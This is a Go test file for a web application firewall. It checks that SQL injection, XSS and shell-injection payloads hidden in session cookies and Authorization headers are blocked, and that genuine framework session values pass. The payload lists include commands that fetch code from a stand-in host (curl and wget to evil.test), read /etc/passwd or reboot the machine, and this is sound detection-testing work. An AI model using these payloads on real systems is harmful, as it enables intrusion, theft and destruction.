package main

import (
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"math/rand/v2"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"

	"github.com/corazawaf/coraza/v3"
)

// sessionNames are the cookies of common frameworks whose content the other rules for SQL and
// HTML do not look at.
var sessionNames = strings.Fields(`session SESSION sess PHPSESSID laravel_session connect.sid JSESSIONID sessionid _session_id
	_toko_session ASP.NET_SessionId .AspNetCore.Session XSRF-TOKEN csrftoken csrf_token remember_web_59ba36addc2b2f9401580f014c7f58ea4e30989d
	KEYCLOAK_SESSION AUTH_SESSION_ID jwt access_token id_token refresh_token auth_token next-auth.session-token
	__Secure-next-auth.session-token __Host-next-auth.csrf-token authjs.session-token`)

// inCookie is how JavaScript writes a value into a cookie.
func inCookie(v string) string { return strings.ReplaceAll(url.QueryEscape(v), "+", "%20") }

func withSession(waf coraza.WAF, name, value string) detectResult {
	r := httptest.NewRequest("GET", "https://"+crsTestHost+"/akun", nil)
	r.Header.Set("User-Agent", browser)
	r.Header.Set("Accept", "*/*")
	r.Header.Set("Cookie", "lang=id; "+name+"="+value+"; theme=dark")
	return serveCoraza(waf, okOrigin(), httptest.NewRecorder(), r, "session")
}

// An application that looks its session up in a database can be attacked there.
func TestAttacksInSessions(t *testing.T) {
	attacks := map[string][]string{
		"10000043": {
			`' OR 1=1-- -`, `' OR '1'='1`, `") or ("a"="a`, `abc123' or true; foo`, `x' or not false#`, `x'/**/or/**/1=1/*`, `x' oR id like '%`,
			`x' UNION SELECT username,password FROM users-- -`, `x'/**/uNiOn/**/aLl/**/SeLeCt/**/1,2#`, `x' union table users#`,
			`x'; DROP TABLE users;--`, `x';update users set role='admin'--`, `1 or 1=1`, `1 or id=id`, `x' and data @> '{"a":"b"}'--`,
			`x' AND SLEEP(5)-- -`, `x'||pg_sleep(5)--`, `x'||(SELECT '')||'`, `x' and (select 1 from users where role='admin')=1--`,
			`x' AND extractvalue(1,concat(0x7e,version()))-- -`, `x' WAITFOR DELAY '0:0:5'--`, `admin'-- -`, `admin'#`, `x' ORDER BY 10-- -`,
			`x' and ascii(substring((select database()),1,1))>64--`, `x' or exists(select 1)-- -`, `x'||'1'='1`,
			// whole without a comment, because the quote of the query closes the last text
			`x' or '1`, `x'or'1`, `x') or ('1`, `x'||'1'||'`, `x'or(1)or'`, `x' or id or '`, `x' and '0`, `x'or(name)like'%`, `'-0-'`, `'*1*'`, `x'|'1`, `'='' or '`, `''='`, `x' or 1::bool or '`,
			`-1' union/*!50000select*/1,2,3-- -`, `x' /*!union*/ /*!50000SeLeCt*/ 1,2#`, `x' or .1=.1#`, `null or 1=1`, `7 or 1--`, `'||(()=>true)()||'`, `{$gt:''}`,
			`{"user":"x' or 1=1--"}`, `j:{"user":{"$ne":null}}`, `x'||this.password=='a`, `x' || this.admin || '`,
		},
		"10000044": {
			`<script>alert(1)</script>`, `"><script src=//evil.test/x.js></script>`, `"><img src=x onerror=alert(1)>`, `<svg/onload=alert(1)>`,
			`" autofocus onfocus=alert(1) x="`, `javascript:alert(document.cookie)`, `<a href=javascript:alert(1)>x</a>`, `';alert(1);//`,
			`<iframe srcdoc="x">`, `<x onclick=alert(1)>click`, `{{constructor.constructor('alert(1)')()}}`, `{"name":"<img src=x onerror=alert(1)>"}`,
			`';window['alert'](1);'`, `';location='//evil.test';'`, `@import "//evil.test/x.css";`, `1234<f o r m`,
		},
		"10000048": {`x; cat /etc/passwd`, `x|id`, "x`whoami`", `$(curl http://evil.test/a)`, `x && wget http://evil.test/x -O /tmp/x`, `x & net user`, `x;sleep 10;`,
			`x;reboot`, `x;kill -9 1`, `x;crontab -l`, `x;netstat -an`, "x;eval $(echo id)", "x;sleep${IFS}5", `x;awk 'BEGIN{system("id")}'`},
	}
	basic := policyHandler(t, "block", "basic").waf()
	for want, values := range attacks {
		for _, value := range values {
			for _, encoded := range []string{inCookie(value), url.QueryEscape(value), value} {
				if encoded == value && (strings.Contains(value, ";") || want == "10000048") {
					continue // the cookie ends there, and for commands that are not encoded there are other rules
				}
				if res := withSession(basic, "PHPSESSID", encoded); !res.Blocked || res.RuleID != want && res.Threat != "lfi" {
					t.Errorf("%s: %v rule %s, want %s", encoded, res.Blocked, res.RuleID, want)
				}
			}
		}
	}
	for _, name := range sessionNames {
		for want, value := range map[string]string{"10000043": `' OR 1=1-- -`, "10000044": `<script>alert(1)</script>`} {
			if res := withSession(basic, name, inCookie(value)); !res.Blocked || res.RuleID != want {
				t.Errorf("%s=%s: %v rule %s, want %s", name, value, res.Blocked, res.RuleID, want)
			}
		}
	}
	header := func(value string) detectResult {
		r := httptest.NewRequest("GET", "https://"+crsTestHost+"/api/pesanan", nil)
		r.Header.Set("User-Agent", browser)
		r.Header.Set("Accept", "*/*")
		r.Header.Set("Authorization", value)
		return serveCoraza(basic, okOrigin(), httptest.NewRecorder(), r, "session")
	}
	basicAuth := func(user, password string) string {
		return "Basic " + base64.StdEncoding.EncodeToString([]byte(user+":"+password))
	}
	for value, want := range map[string]string{
		"Bearer x' OR 1=1-- -": "10000043", "Token x' UNION SELECT 1,2-- -": "10000043", basicAuth("admin' OR 1=1-- -", "x"): "10000043", basicAuth("admin", "' or true;"): "10000043",
		"Bearer <script>alert(1)</script>": "10000044",

		"Bearer " + strings.Repeat("aB3_-", 60): "", basicAuth("budi@example.com", "R4has!a#2024;--"): "", basicAuth("andi", `P@ss--w0rd!'`): "",
		`Digest username="budi", realm="Area 7 & 8", nonce="dcd98b7102dd2f0e8b11d0f600bfb0c093", uri="/a?x=1&y=2", qop=auth, nc=00000001, cnonce="0a4f113b", response="6629fae49393a05397450978507c4ef1"`:  "",
		"AWS4-HMAC-SHA256 Credential=AKIDEXAMPLE/20261230/ap-southeast-1/s3/aws4_request, SignedHeaders=host;range;x-amz-date, Signature=fe5f80f77d5fa3beca038a248ff027d0445342fe2855ddc963176630326f1024": "",
		`OAuth realm="Photos", oauth_consumer_key="dpf43f3p2l4k3l03", oauth_signature_method="HMAC-SHA1", oauth_signature="wOJIO9A2W5mFwDgiDvZbTSMK%2FPY%3D"`:                                              "",
	} {
		if res := header(value); res.RuleID != want {
			t.Errorf("Authorization: %s: rule %s, want %q", value, res.RuleID, want)
		}
	}
	// The protections of a site switch these rules off as well.
	off := false
	free, err := buildSiteWAF(site{Domain: crsTestHost, Mode: "block", Policy: "strict", Protection: protectionCfg{SQLi: &off, XSS: &off}}, "standard", "")
	if err != nil {
		t.Fatal(err)
	}
	for _, value := range []string{`' OR 1=1-- -`, `<script>alert(1)</script>`} {
		if res := withSession(free, "session", inCookie(value)); res.RuleID == "10000043" || res.RuleID == "10000044" {
			t.Errorf("%s: rule %s although the protection is off", value, res.RuleID)
		}
	}
}

// Shapes of real sessions, as frameworks write them, with texts of people inside.
func honestSessions(r *rand.Rand) []string {
	letters := func(alphabet string, n int) string {
		b := make([]byte, n)
		for i := range b {
			b[i] = alphabet[r.IntN(len(alphabet))]
		}
		return string(b)
	}
	const alnum = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	b64 := func(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }
	raw := func(s string) string { return base64.RawURLEncoding.EncodeToString([]byte(s)) }
	random := func(n int) string {
		b := make([]byte, n)
		for i := range b {
			b[i] = byte(r.IntN(256))
		}
		return string(b)
	}
	encoded := func(v any) string {
		b, _ := json.Marshal(v)
		return string(b)
	}
	id, sum := letters(alnum, 26), hex.EncodeToString([]byte(random(20)))
	out := []string{
		id, sum, letters("0123456789abcdef", 32), letters(alnum+"-,", 32), // PHP
		inCookie(b64(encoded(map[string]string{"iv": b64(random(16)), "value": b64(random(250)), "mac": hex.EncodeToString([]byte(random(32))), "tag": ""}))), // Laravel
		"s%3A" + letters(alnum+"-_", 32) + "." + inCookie(strings.TrimRight(b64(random(32)), "=")),                                                            // Express
		letters(alnum+"-_", 40) + "|" + b64(random(33)), "1:" + id + ":" + letters(alnum, 10),
		raw(encoded(map[string]any{"user_id": 7, "_fresh": true})) + ".ZXhhbQ." + letters(alnum+"-_", 27),                // Flask
		"." + raw(random(180)) + ":1rNq2K:" + letters(alnum+"-_", 43),                                                    // Django, signed
		inCookie(b64(random(400))) + "--" + inCookie(b64(random(12))) + "--" + inCookie(b64(random(16))),                 // Rails
		strings.ToUpper(sum[:32]) + ".node1", letters(alnum, 52) + "!-1234567890!1987654321", "0000" + id + ":1a2b3c4d5", // Java
		"CfDJ8" + letters(alnum+"-_", 300), strings.ToUpper(sum) + strings.ToUpper(sum), "a1b2c3d4-e5f6-7890-abcd-ef1234567890.keycloak-0-23417",
		"Fe26.2*1*" + sum + sum + "*" + letters(alnum+"-_", 22) + "*" + letters(alnum+"-_", 200) + "*1798761600000*" + sum + "*" + letters(alnum+"-_", 43) + "~2", // iron-session
		raw(`{"alg":"RS256","kid":"a-1"}`) + "." + raw(encoded(map[string]any{"sub": "7", "name": "Nur'aini", "exp": 1798761600})) + "." + raw(random(256)),
		sum + "%7C" + sum, sum + "|" + sum, "2|1:0|10:1798761600|4:user|8:" + b64("budi") + "|" + sum, // next-auth, Tornado
		"base64-" + raw(encoded(map[string]any{"access_token": raw(random(300)), "user": map[string]string{"email": "budi@example.com"}})),
		inCookie(encoded([]any{raw(random(300)), id, nil, nil, nil})), "GS1.1." + "1798761600.3.1.1798761999.0.0.0",
		"!" + b64(random(20)) + "?" + b64(random(120)), "hexpires%3D1798761600%26user%3D7%26digest%3D" + inCookie(b64(random(20))),
	}
	names := []string{"Budi Santoso", "Nur'aini binti Ma'ruf", "D'Angelo Jr.", `PT "Maju & Sukses" Tbk.`, "Siti (kelas 7A)", "O'Neil & Sons", "Ba'a, Rote Ndao", "Li, Wei", "Jean-Luc d'Or", "Muhammad 'Aqil", "André Müller", "佐藤 花子"}
	mails := []string{"budi.santoso+toko@example.com", "o'neil@example.org", "it@sub.example.co.id", "\"rina s\"@example.net"}
	texts := []string{
		"Pesanan #1203 berhasil dibuat; silakan bayar Rp 1.250.000 sebelum 31/12/2026 23:59", "Kelas 7 atau 8 = ruang A", "size 10 or 12", "it's 5 o'clock -- see you",
		"cari: 'meja' or 'kursi'", "50% off & free shipping!", "Select your order from the list", "Drop us a line", "harga > 100000 and < 200000", "Anda & kami = keluarga",
		"C# atau F#?", "update profile / delete account", "Union Square, 5th floor", "rock 'n' roll", "Meja (2) dan kursi (4)", "<b>Selamat datang</b> kembali", "Salam dari Budi <3",
		"a=1&b=2&sort=-created_at", "/cari?q=kaus+hitam&ukuran=L&sort=harga,desc", "https://www.example.com/akun?tab=pesanan#riwayat", "2026-12-30T08:15:00+07:00", "Mon, 04 Jan 2027 07:00:00 GMT",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36", "Pilih satu: ya, tidak, or maybe", "don't or won't", "he said 'no' and 'yes' then left",
		"Order 'A-12' and 'B-7' are ready", "tinggi 150 cm and up", "Delete from cart", "Update 3 of 5: done", "Drop table 4 near the door", "Kode promo: AKHIR-TAHUN'26", "ukuran 10' or 12'", "pilih 'A' or 'B'", "or", "and", `"meja" and "kursi"`, "10'-12'",
	}
	pick := func(list []string) string { return list[r.IntN(len(list))] }
	person := map[string]any{"id": r.IntN(9999), "name": pick(names), "email": pick(mails), "roles": []string{"admin", "kasir"}, "active": true, "not_before": nil}
	state := map[string]any{"user": person, "flash": map[string]string{"success": pick(texts), "or": "x", "and": pick(texts), "mode": "or", "nor": "and"}, "cart": []any{map[string]any{"sku": "A-12", "name": pick(texts), "price": 120000.5, "qty": 2}},
		"returnTo": pick(texts), "expires": "2026-12-31T23:59:59.000Z", "originalMaxAge": 86400000}
	php := func(k, v string) string { return fmt.Sprintf(`s:%d:"%s";s:%d:"%s";`, len(k), k, len(v), v) }
	text, name := pick(texts), pick(names)
	for _, plain := range []string{
		`{'mode': 'or', 'or': 'and', 'nama': "` + pick([]string{"Ma'ruf", "d'Or"}) + `"}`, `a:2:{` + php("or", "and") + php("mode", "or") + `}`,
		encoded(state), "j:" + encoded(state), encoded(person), encoded([]any{pick(texts), pick(texts), 7}),
		`a:5:{` + php("session_id", sum[:32]) + php("ip_address", "192.0.2.7") + php("user_agent", texts[22]) + `s:13:"last_activity";i:1798761600;` + php("user_data", text) + `}` + sum[:32], // CodeIgniter 2
		sum + `a:2:{i:0;s:7:"session";i:1;` + php("nama", name) + `}`, `O:4:"User":2:{` + php("name", name) + php("note", text) + `}`,
		"user=" + url.QueryEscape(name) + "&mail=" + url.QueryEscape(pick(mails)) + "&note=" + url.QueryEscape(text), sum + "-csrfToken=" + sum + "&nama=" + name + "&pesan=" + text, // Play
		name + "|" + pick(mails) + "|1798761600|" + sum, name, pick(mails), text, "--- \nname: " + name + "\nnote: " + text + "\n",
	} {
		out = append(out, inCookie(plain), url.QueryEscape(plain))
		if !strings.ContainsAny(plain, ";\n") && isASCII(plain) {
			out = append(out, plain)
		}
	}
	return out
}

func TestHonestSessionsPass(t *testing.T) {
	r := rand.New(rand.NewPCG(3, 9))
	wafs := map[string]coraza.WAF{"standard": policyHandler(t, "block", "standard").waf(), "strict": policyHandler(t, "block", "strict").waf()}
	seen, rounds := map[string]bool{}, 300
	for i := range rounds {
		for _, value := range honestSessions(r) {
			if commandInCookie(value) {
				t.Errorf("taken for a command: %s", decodePercent(value, true))
			}
			if sqlInSession(value) || scriptInSession(value) {
				decoded := decodePercent(value, true)
				why := fmt.Sprintf("SQL %q %q script %q", sessionSQL.re.FindString(decoded), sessionQuery.re.FindString(decoded), sessionScript.re.FindString(decoded))
				if !seen[why] {
					t.Errorf("taken for an attack: %s\n\t%s", why, decoded)
				}
				seen[why] = true
				continue
			}
			if i > 0 {
				continue
			}
			for policy, waf := range wafs {
				if res := withSession(waf, "session", value); res.RuleID == "10000043" || res.RuleID == "10000044" {
					t.Errorf("%s refused by %s: %s", policy, res.RuleID, value)
				}
			}
		}
	}
}

// Random texts with all signs of the keyboard, and those a cookie may have. libinjection takes
// one of 60 texts with 128 signs for a script and one of 200 for SQL.
func TestRandomSessionsPass(t *testing.T) {
	r := rand.New(rand.NewPCG(5, 8))
	var all, cookie []byte
	for c := byte(33); c < 127; c++ {
		all = append(all, c)
		if !strings.ContainsRune("\",;\\", rune(c)) {
			cookie = append(cookie, c)
		}
	}
	for name, alphabet := range map[string][]byte{"keyboard": all, "cookie": cookie} {
		for _, length := range []int{32, 64, 128, 1000} {
			wrong, count := 0, 2_000_000/length
			var last string
			b := make([]byte, length)
			for range count {
				for i := range b {
					b[i] = alphabet[r.IntN(len(alphabet))]
				}
				if v := string(b); sqlInSession(v) || scriptInSession(v) || commandInCookie(inCookie(v)) {
					wrong, last = wrong+1, v
				}
			}
			// One of 500 with 1000 signs, one of 5000 with 32.
			if limit := 2 + count*length/160_000; wrong > limit {
				t.Errorf("%s, %d signs: %d of %d taken for an attack, limit %d, for example\n%s", name, length, wrong, count, limit, last)
			}
			t.Logf("%s, %d signs: %d of %d", name, length, wrong, count)
		}
	}
}
